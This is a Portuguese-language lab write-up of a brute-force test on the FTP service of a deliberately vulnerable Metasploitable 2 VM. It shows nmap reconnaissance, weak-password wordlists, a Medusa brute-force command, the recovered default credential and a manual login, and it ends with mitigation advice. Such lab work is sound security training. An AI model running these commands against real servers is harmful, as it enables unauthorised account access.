# Etapa 1 — Teste de Força Bruta em FTP com Medusa

> [← Etapa anterior: Ambiente e Reconhecimento](ambiente.md) | [README principal](../README.md) | [Próxima etapa: Análise Web (DVWA) →](ataque-web.md)

## 1. Objetivo

Realizar uma avaliação controlada do serviço FTP da máquina **Metasploitable 2**, utilizando o **Kali Linux** e a ferramenta **Medusa**, para identificar credenciais fracas ou padrão e validar manualmente o acesso obtido.

## 2. Ambiente Utilizado

| Item | Configuração |
|---|---|
| Máquina atacante | Kali Linux (`192.168.56.102`) |
| Máquina alvo | Metasploitable 2 (`192.168.56.101`) |
| Virtualização / Rede | VirtualBox — Host-Only |
| Ferramentas | Nmap 7.99, Medusa v2.3, cliente `ftp` |
| Serviço / Porta | FTP — `21/tcp` (`vsftpd 2.3.4`) |

## 3. Verificação Direcionada da Porta 21

Após o reconhecimento geral, a porta `21/tcp` foi validada de forma direcionada com detecção de versão:

```bash
nmap -sV -p 21 192.168.56.101
```

**Resultado:** porta `21/tcp` aberta, executando `vsftpd 2.3.4` em sistema Unix.

![Verificação da porta 21 FTP com Nmap](../images/ftp/nmap-porta-21.png)

## 4. Preparação das Wordlists e Execução com Medusa

Para o teste controlado, foram utilizadas duas wordlists simples armazenadas em [`wordlists/`](../wordlists):

- [`usuarios.txt`](../wordlists/usuarios.txt): `msfadmin`, `admin`, `user`, `guest` (4 usuários)
- [`senhas.txt`](../wordlists/senhas.txt): `123456`, `admin123`, `kali123`, `senha123`, `msfadmin`, `teste123`, `123456789` (7 senhas)

Comando executado no Kali Linux com 6 tarefas paralelas (`-t 6`):

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp -t 6
```

### Resultado obtido

O Medusa testou as combinações e identificou imediatamente a credencial padrão do laboratório:

```text
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

## 5. Validação Manual do Acesso

Para eliminar qualquer possibilidade de falso positivo, foi realizada a autenticação manual via cliente FTP:

```bash
ftp 192.168.56.101
```

Após informar usuário `msfadmin` e senha `msfadmin`, o servidor respondeu:

```text
220 (vsFTPd 2.3.4)
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
```

![Simulação de ataque brute force FTP com Medusa e validação manual](../images/ftp/medusa-ftp-e-validacao.png)

## 6. Conclusão

O teste confirmou que o serviço FTP (`vsftpd 2.3.4`) aceitava credenciais padrão/previsíveis (`msfadmin:msfadmin`) sem mecanismos de bloqueio de conta ou limitação de taxa (*rate limiting*) frente a múltiplas tentativas consecutivas em paralelo.

## 7. Recomendações de Mitigação

- **Substituir o protocolo FTP por SFTP ou FTPS**, garantindo criptografia tanto das credenciais em trânsito quanto dos dados transferidos.
- **Eliminar credenciais padrão e senhas fracas**, adotando política de senhas fortes e exclusivas.
- **Aplicar bloqueio temporário ou limitação de tentativas (*rate limiting* / Fail2ban)** após falhas consecutivas de login.
- **Monitorar e gerar alertas** para picos de falhas de autenticação em logs de serviço.
- **Desativar o serviço FTP** quando não houver necessidade operacional ou restringir o acesso por firewall/VPN.

---

**Status da etapa:** Concluída e validada manualmente.
